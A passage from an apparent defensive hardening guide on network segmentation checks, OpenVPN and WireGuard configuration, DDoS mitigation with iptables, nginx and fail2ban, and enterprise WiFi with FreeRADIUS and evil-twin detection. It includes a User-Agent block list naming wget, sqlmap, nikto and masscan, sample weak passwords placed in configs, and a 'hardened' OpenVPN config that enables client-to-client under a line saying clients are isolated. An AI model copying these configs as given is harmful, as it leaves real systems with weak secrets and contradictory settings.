    --group-name "sg-app-tier" \
    --description "App tier — inbound from web tier only"

aws ec2 authorize-security-group-ingress \
    --group-name "sg-app-tier" \
    --protocol tcp --port 8080 \
    --source-group sg-web-tier    # References SG ID, not CIDR

# DB tier SG: only accepts from app tier SG on DB port
aws ec2 create-security-group \
    --group-name "sg-db-tier" \
    --description "DB tier — inbound from app tier only"

aws ec2 authorize-security-group-ingress \
    --group-name "sg-db-tier" \
    --protocol tcp --port 5432 \
    --source-group sg-app-tier
```

#### Zero Trust Principles Applied to Network Design

1. **Never trust implicitly based on network location** — a host on the internal network is not automatically trusted. Authenticate every connection.
2. **Verify explicitly** — every access request must be authenticated and authorized, regardless of source VLAN. Implement mTLS between internal services where practical.
3. **Least privilege access** — workstations get the minimum network access needed. A developer workstation should not have direct database access.
4. **Assume breach** — design ACLs assuming any segment may already be compromised. Limit blast radius by restricting what a compromised host can reach.
5. **Log everything** — all inter-VLAN traffic that is permitted (not just dropped) should be logged for forensics.

```bash
# Practical ZT: log ALL permitted inter-VLAN traffic (verbose but forensically valuable)
iptables -A FORWARD -i eth0.30 -o eth0.20 -p tcp --dport 443 \
    -j LOG --log-prefix "fw-permitted-wks-srv: "
```

### Verification

```bash
# Test from each segment — should NOT be able to reach other segments
# From a workstation (VLAN 30): attempt to reach management (VLAN 40)
nmap -sS -p 22 10.0.40.1
# Expected: filtered (no response) or reset

# From DMZ (VLAN 10): attempt to reach workstation segment
nmap -sn 10.0.30.0/24
# Expected: no hosts up

# Verify guest isolation (VLAN 60): cannot reach any internal VLAN
# From a guest host:
traceroute 10.0.20.1    # Should fail after first hop (gateway)
ping 10.0.30.1          # Should fail

# Confirm inter-VLAN ACL drops are being logged
tail -f /var/log/kern.log | grep fw-forward-drop

# Full matrix test: document each permitted/denied path
# Create a table: Source VLAN → Dest VLAN → Expected → Actual
```

### Tools
`iptables` / `nftables`, Linux `ip` (iproute2), Cisco IOS (managed switches), AWS Security Groups, nmap (segmentation verification), Wireshark (VLAN tag inspection), `vlan` package (Linux 802.1Q)

---

## 68. VPN and Remote Access Hardening

### What it is
A VPN (Virtual Private Network) extends a private network over an untrusted network, encrypting traffic between remote clients and internal resources. **OpenVPN** is a mature, widely-deployed TLS-based VPN. **WireGuard** is a modern alternative built into the Linux kernel (5.6+), significantly simpler and faster than OpenVPN, with a smaller attack surface (~4000 lines of code versus ~100,000 for OpenVPN). Both require explicit hardening — default configurations are functional but not hardened. Key hardening vectors: cipher suite selection (eliminate CBC/weak ciphers), certificate-only authentication (disable password auth entirely), TLS 1.2+ enforcement, connection logging, and multi-factor authentication for access. Split tunneling — where only traffic to specific subnets routes through the VPN — is a security risk because the client endpoint is not fully protected while connected to untrusted networks.

### Impact
Without VPN hardening: password auth allows brute force on VPN credentials, weak cipher suites allow downgrade attacks, no MFA means a single credential compromise provides full network access, split tunneling leaves the client endpoint exposed, no logging means VPN access is blind to forensic investigation.

### Detection

```bash
# OpenVPN: check current config for weak settings
grep -E "cipher|tls-version-min|auth|tls-auth|tls-crypt|key-direction" /etc/openvpn/server.conf

# Check if password auth is enabled (should be disabled)
grep "plugin.*auth-pam\|plugin.*openvpn-auth" /etc/openvpn/server.conf

# Check TLS minimum version
grep "tls-version-min" /etc/openvpn/server.conf
# Should be "tls-version-min 1.2" or 1.3

# WireGuard: check interface status
wg show

# Check for weak ciphers in use
nmap --script ssl-enum-ciphers -p 1194 <vpn-server>
```

### Remediation

#### OpenVPN — Hardened Server Configuration

```bash
# Generate strong DH parameters (do this once — takes a few minutes)
openssl dhparam -out /etc/openvpn/dh2048.pem 2048

# Generate TLS auth key (pre-shared key — adds HMAC to all TLS handshakes,
# blocks unauthenticated clients from even initiating the TLS handshake)
openvpn --genkey --secret /etc/openvpn/ta.key

# Or use tls-crypt (newer, preferred over tls-auth — encrypts+authenticates)
openvpn --genkey tls-crypt /etc/openvpn/tc.key
```

**/etc/openvpn/server.conf — hardened:**
```ini
# /etc/openvpn/server.conf

port 1194
proto udp
dev tun

# Certificate-based auth only
ca /etc/openvpn/ca.crt
cert /etc/openvpn/server.crt
key /etc/openvpn/server.key
dh /etc/openvpn/dh2048.pem

# TLS pre-shared key — prevents unauthenticated TLS handshakes (DoS protection)
# tls-auth is the legacy option; tls-crypt (below) is preferred (encrypts the handshake)
tls-crypt /etc/openvpn/tc.key

# Enforce TLS 1.2 minimum
tls-version-min 1.2

# Strong cipher suite — AES-256-GCM (AEAD, no separate HMAC needed)
cipher AES-256-GCM
ncp-ciphers AES-256-GCM:AES-128-GCM

# Authentication algorithm (for data channel when not using AEAD)
auth SHA256

# Server network
server 10.8.0.0 255.255.0.0

# Push routes to clients — full tunnel (no split tunnel)
push "redirect-gateway def1 bypass-dhcp"
push "dhcp-option DNS 1.1.1.1"
push "dhcp-option DNS 8.8.8.8"

# Keepalive and timeouts
keepalive 10 120

# Drop privileges after startup
user nobody
group nogroup

# Persist state across SIGUSR1 signal
persist-key
persist-tun

# Logging — critical for forensics
status /var/log/openvpn/status.log 30   # update every 30s
log-append /var/log/openvpn/openvpn.log
verb 3                                    # verbosity: 3 = connections + errors

# Disable password authentication entirely
# (do NOT include auth-user-pass-verify or plugin auth-pam)

# Maximum connections
max-clients 100

# Prevent clients from seeing each other
client-to-client     # REMOVE this line to isolate clients from each other

# Revocation list (revoke certificates without rekeying the CA)
crl-verify /etc/openvpn/crl.pem
```

**Disable password auth completely:**
```bash
# Confirm no PAM plugin is loaded
grep -v "^#" /etc/openvpn/server.conf | grep "plugin\|auth-user-pass"
# Should return nothing. If plugin lines exist referencing pam/auth, remove them.
```

**Certificate management:**
```bash
# Use Easy-RSA for PKI management
apt install easy-rsa
make-cadir /etc/openvpn/easy-rsa
cd /etc/openvpn/easy-rsa

# Initialize PKI
./easyrsa init-pki
./easyrsa build-ca nopass

# Generate server cert
./easyrsa gen-req server nopass
./easyrsa sign-req server server

# Generate client cert (one per user — revoke individually if compromised)
./easyrsa gen-req client1 nopass
./easyrsa sign-req client client1

# Revoke a compromised client cert
./easyrsa revoke client1
./easyrsa gen-crl
cp pki/crl.pem /etc/openvpn/crl.pem
```

#### WireGuard — Setup and Hardening

WireGuard is simpler than OpenVPN, built into Linux kernel 5.6+, uses modern cryptography (Curve25519, ChaCha20, Poly1305, BLAKE2), and has no cipher negotiation (no downgrade attacks possible).

```bash
# Install
apt install -y wireguard

# Generate server keypair
wg genkey | tee /etc/wireguard/server_private.key | wg pubkey > /etc/wireguard/server_public.key
chmod 600 /etc/wireguard/server_private.key

# Generate client keypair
wg genkey | tee /etc/wireguard/client1_private.key | wg pubkey > /etc/wireguard/client1_public.key

# Generate pre-shared key for client (optional, adds post-quantum resistance layer)
wg genpsk > /etc/wireguard/client1_psk.key
```

**/etc/wireguard/wg0.conf — server:**
```ini
[Interface]
Address = 10.10.0.1/24
ListenPort = 51820
PrivateKey = <contents of server_private.key>

# Enable IP forwarding on server
PostUp = iptables -A FORWARD -i %i -j ACCEPT; iptables -A FORWARD -o %i -j ACCEPT; iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
PostDown = iptables -D FORWARD -i %i -j ACCEPT; iptables -D FORWARD -o %i -j ACCEPT; iptables -t nat -D POSTROUTING -o eth0 -j MASQUERADE

# Logging: WireGuard itself doesn't log — use wg-monitoring or kernel audit
# DNS logging: capture DNS queries via tcpdump on the tunnel interface

[Peer]
# Client 1 — user@example.com
PublicKey = <contents of client1_public.key>
PresharedKey = <contents of client1_psk.key>
AllowedIPs = 10.10.0.2/32
```

**Client config:**
```ini
[Interface]
Address = 10.10.0.2/32
PrivateKey = <contents of client1_private.key>
DNS = 1.1.1.1

[Peer]
PublicKey = <server public key>
PresharedKey = <contents of client1_psk.key>
Endpoint = vpn.example.com:51820
# Full tunnel — all traffic through VPN (prevents split tunnel risk)
AllowedIPs = 0.0.0.0/0, ::/0
PersistentKeepalive = 25
```

```bash
# Enable and start WireGuard
wg-quick up wg0
systemctl enable wg-quick@wg0
systemctl start wg-quick@wg0

# Verify
wg show
```

#### Split Tunneling — Why It's a Risk and How to Disable It

Split tunneling routes only traffic destined for specific subnets through the VPN, leaving all other traffic on the untrusted network (coffee shop, hotel WiFi). This means:
- The endpoint is simultaneously on the untrusted network and the corporate network
- Malware on the endpoint has a direct path to internal resources via the VPN tunnel
- DNS requests not matching VPN routes resolve via untrusted DNS

```bash
# OpenVPN: force full tunnel (already in hardened config above)
# push "redirect-gateway def1 bypass-dhcp"

# WireGuard: AllowedIPs = 0.0.0.0/0 routes all traffic through tunnel
# Any more specific AllowedIPs = split tunnel

# Verify on client: after connecting, ALL traffic should route through VPN
ip route show
# Should show: default via 10.8.0.1 dev tun0 (OpenVPN)
#          or: default dev wg0 (WireGuard)
```

#### MFA for VPN Access

```bash
# OpenVPN + Google Authenticator (TOTP)
apt install -y libpam-google-authenticator

# Each VPN user runs:
google-authenticator
# Generates QR code, user scans with Authenticator app

# Configure PAM for OpenVPN
cat >> /etc/pam.d/openvpn << 'EOF'
auth required pam_google_authenticator.so
EOF

# Enable PAM plugin in OpenVPN server.conf
echo "plugin /usr/lib/openvpn/openvpn-auth-pam.so openvpn" >> /etc/openvpn/server.conf
echo "verify-client-cert require" >> /etc/openvpn/server.conf

# Client must authenticate with certificate + TOTP (two factors)
# Client config: add auth-user-pass (prompts for username+TOTP)
```

#### VPN Connection Logging

```bash
# OpenVPN logs connections to /var/log/openvpn/openvpn.log
# Ship to syslog for central collection
echo "syslog openvpn" >> /etc/openvpn/server.conf

# Parse connection events
grep "MULTI: Learn\|client connected\|PUSH_REPLY\|user disconnected" \
    /var/log/openvpn/openvpn.log | tail -20

# WireGuard: no built-in logging — use tcpdump on wg0 or kernel netfilter logging
# Log all new connections to wg0
iptables -A INPUT -i wg0 -m conntrack --ctstate NEW \
    -j LOG --log-prefix "wireguard-new-conn: "

# Or: periodically capture wg show output
watch -n 30 'wg show wg0 | tee -a /var/log/wireguard-connections.log'
```

### Verification

```bash
# OpenVPN: confirm TLS version and cipher
# Connect with a client, then on server check log:
grep "Data Channel\|Control Channel\|TLS.*version" /var/log/openvpn/openvpn.log
# Expected: AES-256-GCM, TLS 1.2 or 1.3

# Test that password auth is rejected
openvpn --config client.ovpn --auth-user-pass /dev/stdin <<< $'user\nwrongpass'
# Expected: TLS handshake failure or AUTH_FAILED (not prompting for cert = cert is working)

# WireGuard: confirm tunnel is up and routing
wg show           # shows peer handshake time — should be recent
ping 10.10.0.1   # ping server through tunnel from client

# Verify full tunnel is enforced (from VPN client)
curl ifconfig.me   # should return VPN server's IP, not client's public IP

# Test certificate revocation
# Revoke a cert, try to connect with it
# Expected: VERIFY ERROR: certificate has been revoked
```

### Tools
OpenVPN, WireGuard, Easy-RSA (PKI management), `libpam-google-authenticator` (TOTP MFA), nmap `ssl-enum-ciphers` (cipher verification), `wg` (WireGuard CLI)

---

## 69. DDoS Mitigation

### What it is
A Distributed Denial of Service (DDoS) attack floods a target with traffic or requests to exhaust resources — bandwidth, CPU, connection table, memory — making services unavailable to legitimate users. **Volumetric attacks** (UDP/ICMP floods) overwhelm bandwidth. **Protocol attacks** (SYN floods, fragmented packets) exhaust stateful firewall/load balancer connection tables. **Application layer attacks** (HTTP GET/POST floods, Slowloris, DNS amplification) target server-side resource exhaustion and are harder to distinguish from legitimate traffic. Mitigation requires layered response: rate limiting at the application layer, connection limits at the web server, fail2ban for pattern-based blocking, upstream provider scrubbing for volumetric attacks, and CDN/proxy services (Cloudflare) that absorb attack traffic before it reaches origin infrastructure.

### Impact
Without DDoS mitigation: service unavailability during attacks (ranging from minutes to days), revenue loss, reputational damage, SLA breaches, and potential amplification of other attacks (DDoS as a smokescreen while the attacker does something else). Application-layer attacks can bring down servers with relatively low traffic rates — a Slowloris attack with 100 connections can exhaust Apache's connection pool.

### Detection

```bash
# Identify if current traffic is a DDoS vs legitimate spike
# Check connection count by source IP
ss -tn state established | awk '{print $5}' | cut -d: -f1 | sort | uniq -c | sort -rn | head -20
# A DDoS: many IPs with high connection counts. Legitimate spike: normal distribution.

# Check total concurrent connections
ss -s
# Under attack: estab count will be very high

# SYN flood indicator: high SYN_RECV count
ss -tn state syn-recv | wc -l
# Normal: <100. Under SYN flood: thousands.

# Check nginx access log for request flood
tail -f /var/log/nginx/access.log | awk '{print $1}' | sort | uniq -c | sort -rn | head -10
# Single IP with thousands of requests = HTTP flood

# Bandwidth check
iftop -i eth0         # real-time bandwidth by connection
nethogs eth0          # bandwidth by process
cat /proc/net/dev     # raw byte counters

# Check for amplification (large inbound UDP)
tcpdump -i eth0 'udp and inbound' -c 100 | awk '{print $NF}' | sort | uniq -c | sort -rn
```

### Remediation

#### SYN Flood Protection — Kernel TCP Hardening

```bash
# Enable SYN cookies (kernel-level SYN flood protection)
echo "net.ipv4.tcp_syncookies = 1" >> /etc/sysctl.conf

# Reduce SYN-ACK retries (fail faster under flood)
echo "net.ipv4.tcp_synack_retries = 2" >> /etc/sysctl.conf

# Increase backlog queue size (absorb burst SYNs before SYN cookies kick in)
echo "net.ipv4.tcp_max_syn_backlog = 4096" >> /etc/sysctl.conf

# Reduce time in TIME_WAIT state (free connection table faster)
echo "net.ipv4.tcp_fin_timeout = 15" >> /etc/sysctl.conf

# Reuse TIME_WAIT sockets for new connections
echo "net.ipv4.tcp_tw_reuse = 1" >> /etc/sysctl.conf

# Increase local port range (more outbound connections possible)
echo "net.ipv4.ip_local_port_range = 1024 65535" >> /etc/sysctl.conf

# Apply immediately
sysctl -p
```

#### Rate Limiting — iptables (network layer)

```bash
# Rate limit new connections per source IP — blocks most automated floods
# Allow max 25 new TCP connections per second from a single IP
iptables -A INPUT -p tcp --syn -m connlimit --connlimit-above 25 \
    --connlimit-mask 32 -j REJECT --reject-with tcp-reset

# ICMP rate limit (blocks ICMP flood, allows legitimate ping)
iptables -A INPUT -p icmp -m limit --limit 10/second --limit-burst 20 -j ACCEPT
iptables -A INPUT -p icmp -j DROP

# UDP rate limit (blocks UDP amplification reflection attacks)
iptables -A INPUT -p udp -m limit --limit 50/second --limit-burst 100 -j ACCEPT
iptables -A INPUT -p udp -j DROP

# Port scan / rapid connection attempt detection
iptables -A INPUT -p tcp --dport 80 -m state --state NEW \
    -m recent --set --name HTTP_FLOOD --rsource
iptables -A INPUT -p tcp --dport 80 -m state --state NEW \
    -m recent --update --seconds 1 --hitcount 50 --name HTTP_FLOOD --rsource \
    -j DROP
```

#### nginx Rate Limiting (application layer)

```nginx
# /etc/nginx/nginx.conf — rate limiting zones (in http block)
http {
    # Define rate limit zones
    # $binary_remote_addr = client IP (binary format = less memory than $remote_addr)
    # zone=http_limit:10m = 10MB memory for the zone (holds ~160,000 IPs)
    # rate=30r/m = 30 requests per minute per IP
    limit_req_zone $binary_remote_addr zone=general:10m rate=30r/m;
    limit_req_zone $binary_remote_addr zone=login:10m rate=5r/m;
    limit_req_zone $binary_remote_addr zone=api:10m rate=60r/m;

    # Connection limit zone
    limit_conn_zone $binary_remote_addr zone=conn_limit:10m;

    # Return 429 (Too Many Requests) instead of 503 on rate limit hit
    limit_req_status 429;
    limit_conn_status 429;
}
```

```nginx
# /etc/nginx/sites-available/your-app.conf
server {
    # General rate limiting
    limit_req zone=general burst=50 nodelay;
    limit_conn conn_limit 30;   # max 30 concurrent connections per IP

    # Login endpoint — stricter
    location /login {
        limit_req zone=login burst=10 nodelay;
        proxy_pass http://127.0.0.1:8000;
    }

    # API — higher limit
    location /api/ {
        limit_req zone=api burst=100 nodelay;
        proxy_pass http://127.0.0.1:8000;
    }

    # Block common DDoS tools by User-Agent
    if ($http_user_agent ~* "(libwww-perl|wget|python-requests|scrapy|nikto|sqlmap|masscan)") {
        return 403;
    }

    # Limit request body size (prevents large POST floods from consuming CPU)
    client_max_body_size 10m;
    client_body_timeout 10s;
    client_header_timeout 10s;
    keepalive_timeout 30s;
    send_timeout 10s;
}
```

#### fail2ban — Automatic IP Banning

```bash
# Install
apt install -y fail2ban

# /etc/fail2ban/jail.local — configure jails
cat > /etc/fail2ban/jail.local << 'EOF'
[DEFAULT]
bantime  = 3600          # ban for 1 hour
findtime = 600           # look at last 10 minutes
maxretry = 5             # ban after 5 failures
banaction = iptables-multiport

[sshd]
enabled  = true
port     = ssh
filter   = sshd
logpath  = /var/log/auth.log
maxretry = 3
bantime  = 86400         # SSH failures = 24h ban

[nginx-http-auth]
enabled  = true
port     = http,https
filter   = nginx-http-auth
logpath  = /var/log/nginx/error.log

[nginx-limit-req]
enabled  = true
port     = http,https
filter   = nginx-limit-req
logpath  = /var/log/nginx/error.log
maxretry = 10
bantime  = 3600

[nginx-botsearch]
enabled  = true
port     = http,https
filter   = nginx-botsearch
logpath  = /var/log/nginx/access.log
maxretry = 2
EOF

systemctl enable fail2ban && systemctl start fail2ban

# Monitor bans
fail2ban-client status
fail2ban-client status nginx-limit-req
fail2ban-client status sshd

# Manually ban an IP immediately
fail2ban-client set sshd banip 1.2.3.4

# Unban an IP
fail2ban-client set sshd unbanip 1.2.3.4
```

#### Slowloris Protection (nginx)

```nginx
# Slowloris holds connections open by sending partial headers slowly,
# exhausting the server's connection pool.
# In nginx.conf:
http {
    client_header_timeout  10s;   # Drop if headers not fully received in 10s
    client_body_timeout    10s;   # Drop if body not fully received in 10s
    keepalive_timeout      30s;   # Close idle keepalive connections
    keepalive_requests     100;   # Max requests per keepalive connection
    send_timeout           10s;
    reset_timedout_connection on; # Reset timed-out connections (free TCP state)
}
```

#### Cloudflare — Upstream Scrubbing

For volumetric attacks exceeding your server's bandwidth:

1. **Enable Cloudflare proxy** (orange cloud in DNS settings) — Cloudflare becomes the public face, your origin IP is hidden
2. **Under Attack Mode** (Security > Settings > Security Level: Under Attack) — presents JS challenge to all visitors
3. **Rate Limiting Rules** (Security > WAF > Rate Limiting):
   - URL: `*`, requests: >1000/min from single IP → block for 1 hour
4. **Firewall Rules** — block specific countries or ASNs if attack is geographically concentrated
5. **Origin IP protection** — ensure your actual server only accepts connections from Cloudflare IPs:

```bash
# Whitelist only Cloudflare IPs on your origin server
# Download current Cloudflare IP ranges
wget https://www.cloudflare.com/ips-v4 -O /tmp/cf_ips.txt

# Create iptables rule: allow only Cloudflare on port 443
iptables -A INPUT -p tcp --dport 443 -j DROP  # Default drop

while IFS= read -r cidr; do
    iptables -I INPUT -p tcp --dport 443 -s "$cidr" -j ACCEPT
done < /tmp/cf_ips.txt

# Also allow 80 for HTTP→HTTPS redirect
while IFS= read -r cidr; do
    iptables -I INPUT -p tcp --dport 80 -s "$cidr" -j ACCEPT
done < /tmp/cf_ips.txt
```

#### Anycast DNS as Mitigation Layer

Anycast DNS routes DNS queries to the nearest anycast node, distributing DNS flood traffic across a global network rather than concentrating it on a single server. Using managed DNS providers (Cloudflare DNS, Route53, NS1) provides inherent anycast protection. This protects against DNS amplification attacks targeting your authoritative name servers.

```bash
# Move authoritative DNS to Cloudflare (eliminates self-hosted DNS DDoS risk)
# Update registrar NS records to:
# arturo.ns.cloudflare.com
# vida.ns.cloudflare.com

# Verify DNS is served via anycast (different routing from different locations)
# From multiple locations: dig @1.1.1.1 example.com NS
# Should resolve quickly from all geographic locations
```

### Verification

```bash
# Test nginx rate limiting (from test host — not production)
# Use ab (Apache Bench) to send 200 requests at concurrency 50
ab -n 200 -c 50 https://target.com/login
# Should see non-2xx responses after hitting rate limit threshold

# Verify SYN cookie protection is active
sysctl net.ipv4.tcp_syncookies  # should return = 1

# Test fail2ban is running and responsive
fail2ban-client status   # should list all active jails

# Simulate SSH brute force to confirm fail2ban bans (on test server only)
for i in {1..6}; do ssh -o BatchMode=yes -o ConnectTimeout=3 baduser@localhost; done
fail2ban-client status sshd | grep "Banned IP"

# Verify Cloudflare is proxying (origin IP should not be returned)
dig target.com A
# Should return Cloudflare IPs (104.16.x.x, 172.67.x.x), not your server IP
```

### Tools
nginx (`limit_req`, `limit_conn`), `fail2ban`, iptables (`connlimit`, `recent`), `sysctl` (TCP hardening), Cloudflare (CDN + WAF + DDoS protection), `ab` / `wrk` (load testing for verification), `ss`, `iftop`, `nethogs`

---

## 70. WiFi Security (Enterprise)

### What it is
Enterprise WiFi security moves beyond the home WPA2-PSK model (single shared password) to per-user authentication via 802.1X — each user has individual credentials, access is logged per-user, and compromised credentials can be revoked without rekeying the entire network. **WPA3** (Wi-Fi Protected Access 3) is the current generation: WPA3-Enterprise adds 192-bit security mode and eliminates the TKIP fallback. **FreeRADIUS** is the open-source RADIUS server that handles 802.1X authentication. **EAP-TLS** (Extensible Authentication Protocol - Transport Layer Security) is the strongest EAP method — client and server both present certificates, eliminating credential-based attacks entirely. Rogue AP detection identifies unauthorized access points, including evil twin attacks (attacker deploys an AP with the same SSID to capture credentials or inject traffic).

### Impact
Without enterprise WiFi security: WPA2-PSK can be attacked with PMKID capture (no client deauth required) and offline dictionary attack, a single compromised employee reveals the key to all WiFi access, no per-user audit trail, no ability to revoke individual access, rogue APs and evil twins go undetected, WPS is trivially cracked in hours (Pixie Dust attack).

### Detection

```bash
# Scan for WPS-enabled APs (should be disabled on all enterprise APs)
wash -i wlan0 2>/dev/null
# Any output = WPS enabled somewhere

# Check current authentication type of SSIDs in range
nmcli -f SSID,SECURITY dev wifi list
# WPA2 with pre-shared key = PSK (not enterprise)
# WPA2 Enterprise = 802.1X (correct)

# Passive scan for rogue APs — compare against known AP MAC addresses
airodump-ng wlan0 2>/dev/null | head -40
# Compare BSSIDs against your approved AP inventory

# Check for evil twin: same SSID, different BSSID
airodump-ng wlan0 2>/dev/null | awk '{print $1, $14}' | sort -k2
# Two lines with same ESSID but different BSSID = potential evil twin

# Windows: check current connection security
netsh wlan show interfaces
netsh wlan show profiles
```

### Remediation

#### WPA3 Transition

```bash
# Check AP firmware/hardware support for WPA3
# Most enterprise APs (Cisco Meraki, Aruba, Ubiquiti) support WPA3 via firmware update

# Ubiquiti UniFi: enable WPA3 via controller
# Settings > WiFi > Edit SSID > Security Protocol > WPA3 (or WPA2/WPA3 transition mode)
# Use WPA2/WPA3 mixed mode during transition — maintains compatibility with WPA2 clients
# Pure WPA3 once all clients are migrated

# WPA3-Enterprise (802.1X): configure in AP settings
# Authentication: WPA3-Enterprise
# Encryption: CCMP (AES) — disable TKIP entirely
# Key Management: SAE (WPA3) or SAE+PSK (transition mode)
```

#### FreeRADIUS — 802.1X Authentication Server

```bash
# Install FreeRADIUS
apt install -y freeradius freeradius-utils

# Directory structure
# /etc/freeradius/3.0/
#   clients.conf       — defines trusted NAS (Network Access Servers = your APs)
#   users              — local user database (use for small deployments)
#   mods-enabled/      — enabled modules
#   sites-enabled/     — enabled virtual servers

# Define your wireless access points as RADIUS clients
cat >> /etc/freeradius/3.0/clients.conf << 'EOF'
# Main office AP controller
client ap-controller {
    ipaddr          = 10.0.40.10   # AP controller IP (management VLAN)
    secret          = STRONG_SHARED_SECRET_HERE
    nastype         = other
    shortname       = office-aps
}
EOF

# Add test user (for initial testing — use AD/LDAP for production)
cat >> /etc/freeradius/3.0/users << 'EOF'
# Test user — REMOVE after testing, use LDAP/AD for production
testuser  Cleartext-Password := "testpass"
          Tunnel-Type = VLAN,
          Tunnel-Medium-Type = IEEE-802,
          Tunnel-Private-Group-ID = 30
EOF
```

**FreeRADIUS + EAP-TLS (certificate-based, strongest auth):**
```bash
# Generate CA and certificates for EAP-TLS
cd /etc/freeradius/3.0/certs/

# FreeRADIUS ships with a script — edit ca.cnf and server.cnf first
nano ca.cnf        # Set countryName, organizationName, etc.
nano server.cnf    # Set server certificate details

# Generate CA and server certs
make

# Generate a client certificate (one per user/device)
nano client.cnf    # Set commonName = username or device name
make client.p12    # PKCS12 bundle for client distribution

# Enable EAP module
ln -s /etc/freeradius/3.0/mods-available/eap \
      /etc/freeradius/3.0/mods-enabled/eap

# /etc/freeradius/3.0/mods-enabled/eap — EAP-TLS configuration
# Verify these settings in the eap module:
grep -A 30 "tls-config tls-common" /etc/freeradius/3.0/mods-enabled/eap
```

**Key eap module settings (mods-enabled/eap):**
```
eap {
    default_eap_type = tls       # Force EAP-TLS (certificate only)
    # If you need PEAP/MSCHAPv2 for legacy devices: default_eap_type = peap

    tls-config tls-common {
        private_key_password = whatever
        private_key_file = ${certdir}/server.pem
        certificate_file = ${certdir}/server.pem
        ca_file = ${cadir}/ca.pem
        ca_path = ${cadir}

        # TLS 1.2 minimum
        tls_min_version = "1.2"

        # Strong cipher suites only
        cipher_list = "HIGH:!MD5:!RC4:!DES:!aNULL:!eNULL"

        # Verify client certificates against CRL
        check_crl = yes
    }
}
```

```bash
# Test FreeRADIUS in debug mode
freeradius -X 2>&1 | head -50
# Look for "Listening on auth address" and no error messages

# Test authentication
radtest testuser testpass 127.0.0.1 0 testing123
# Expected: Access-Accept

systemctl enable freeradius && systemctl start freeradius
```

#### FreeRADIUS + Active Directory / LDAP (production)

```bash
# Install winbind for AD integration
apt install -y freeradius-ldap freeradius-krb5 winbind

# Or use ntlm_auth for MSCHAPv2 against AD
# /etc/freeradius/3.0/mods-enabled/ntlm_auth:
# ntlm_auth = "/usr/bin/ntlm_auth --request-nt-key --domain=YOURDOMAIN --username=%{User-Name} --password=%{User-Password}"

# LDAP module — for LDAP-based user lookup
ln -s /etc/freeradius/3.0/mods-available/ldap \
      /etc/freeradius/3.0/mods-enabled/ldap
# Edit /etc/freeradius/3.0/mods-enabled/ldap with your AD/LDAP server details
```

#### Disabling WPS (Mandatory)

```bash
# WPS (Wi-Fi Protected Setup) is vulnerable to Pixie Dust attack — brute-forced in hours
# Disable on ALL access points

# Ubiquiti UniFi: Settings > WiFi > Edit SSID > Advanced > Disable WPS
# Cisco Meraki: Wireless > SSIDs > Edit > Advanced Settings > Disable WPS
# Generic AP (OpenWrt): /etc/config/wireless
uci set wireless.@wifi-device[0].wps_pushbutton='0'
uci commit wireless
wifi reload
```

#### Guest Network Isolation

```bash
# Guest SSID must be on isolated VLAN (VLAN 60 in our architecture)
# AP must tag guest traffic to VLAN 60
# Firewall rule (from section 67): VLAN 60 → no access to any internal VLAN

# Linux hostapd — guest AP configuration
cat > /etc/hostapd/hostapd-guest.conf << 'EOF'
interface=wlan0
ssid=GuestNetwork
hw_mode=g
channel=6
auth_algs=1
wpa=2
wpa_passphrase=GuestPassword123
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP

# Tag traffic to guest VLAN
bridge=br-vlan60
vlan_file=/etc/hostapd/vlan.conf
dynamic_vlan=1
EOF
```

#### Rogue AP Detection — Kismet

```bash
# Install Kismet — passive wireless IDS
apt install -y kismet

# Configure Kismet to monitor all wireless interfaces
# /etc/kismet/kismet.conf
cat >> /etc/kismet/kismet.conf << 'EOF'
source=wlan0:name=monitor0,type=linuxwifi
alertrate=100
alert=APSPOOF,5/min,1/sec  # Alert on SSID spoofing (evil twin detection)
alert=BCASTDISCON,10/min,1/sec  # Deauth flood detection
EOF

# Add your authorized AP MAC addresses
cat > /etc/kismet/authorized_aps.txt << 'EOF'
# Known good APs — BSSID, SSID
AA:BB:CC:DD:EE:01  CorpNetwork
AA:BB:CC:DD:EE:02  CorpNetwork
AA:BB:CC:DD:EE:03  GuestNetwork
EOF

# Start Kismet (as non-root user in kismet group)
usermod -aG kismet $USER
kismet --daemonize --log-prefix /var/log/kismet/

# Kismet web UI: http://localhost:2501 (after setting up user in kismet.conf)

# Check for rogue APs in Kismet log
grep "ALERT\|Rouge\|APSPOOF" /var/log/kismet/*.kismet.log 2>/dev/null || \
    kismetdb_dump_devices --in /var/log/kismet/*.kismet.db \
    --out /tmp/kismet_devices.json 2>/dev/null && \
    python3 -c "
import json
with open('/tmp/kismet_devices.json') as f:
    devices = json.load(f)
for d in devices:
    if 'kismet.device.base.type' in d:
        print(d.get('kismet.device.base.macaddr'), d.get('kismet.device.base.ssid'))
"
```

#### Evil Twin Detection and Response

```bash
# Automated evil twin detection script
# Monitors for any SSID matching your corporate SSIDs but from unauthorized BSSIDs

cat > /usr/local/bin/evil_twin_detect.sh << 'SCRIPT'
#!/bin/bash
MONITOR_IFACE="wlan0mon"
AUTHORIZED_BSSIDS="/etc/kismet/authorized_aps.txt"
ALERT_LOG="/var/log/evil_twin_alerts.log"
CORP_SSIDS="CorpNetwork|CorpNetwork-5G"

# Create monitor interface if needed
if ! ip link show "$MONITOR_IFACE" &>/dev/null; then
    airmon-ng start wlan0 2>/dev/null
fi

# Scan for 30 seconds and check for unauthorized BSSIDs broadcasting corp SSIDs
timeout 30 airodump-ng --output-format csv --write /tmp/apscan "$MONITOR_IFACE" &>/dev/null

if [ -f /tmp/apscan-01.csv ]; then
    while IFS=',' read -r bssid _ _ _ _ _ _ _ _ _ _ _ _ essid _; do
        bssid=$(echo "$bssid" | tr -d ' ')
        essid=$(echo "$essid" | tr -d ' ')

        # Check if SSID matches corp and BSSID is not authorized
        if echo "$essid" | grep -qE "$CORP_SSIDS"; then
            if ! grep -q "$bssid" "$AUTHORIZED_BSSIDS" 2>/dev/null; then
                echo "$(date) EVIL TWIN ALERT: SSID=$essid BSSID=$bssid (UNAUTHORIZED)" \
                    | tee -a "$ALERT_LOG"
                # Send alert (extend with your notification method)
            fi
        fi
    done < /tmp/apscan-01.csv
    rm -f /tmp/apscan-01.csv
fi
SCRIPT

chmod +x /usr/local/bin/evil_twin_detect.sh

# Run via cron every 5 minutes
echo "*/5 * * * * root /usr/local/bin/evil_twin_detect.sh" >> /etc/cron.d/evil-twin-detect
```

#### WIDS Deployment (Wireless Intrusion Detection System)

Enterprise WIDS options:
- **Kismet** — open-source, passive sensor-based, runs on commodity hardware or dedicated probes
- **Cisco Adaptive Wireless IPS** — built into Cisco Meraki/Catalyst infrastructure
- **Aruba RFProtect** — for Aruba networks
- **Zeek + WiFi** — behavioral analysis on captured wireless traffic

Minimum WIDS should detect:
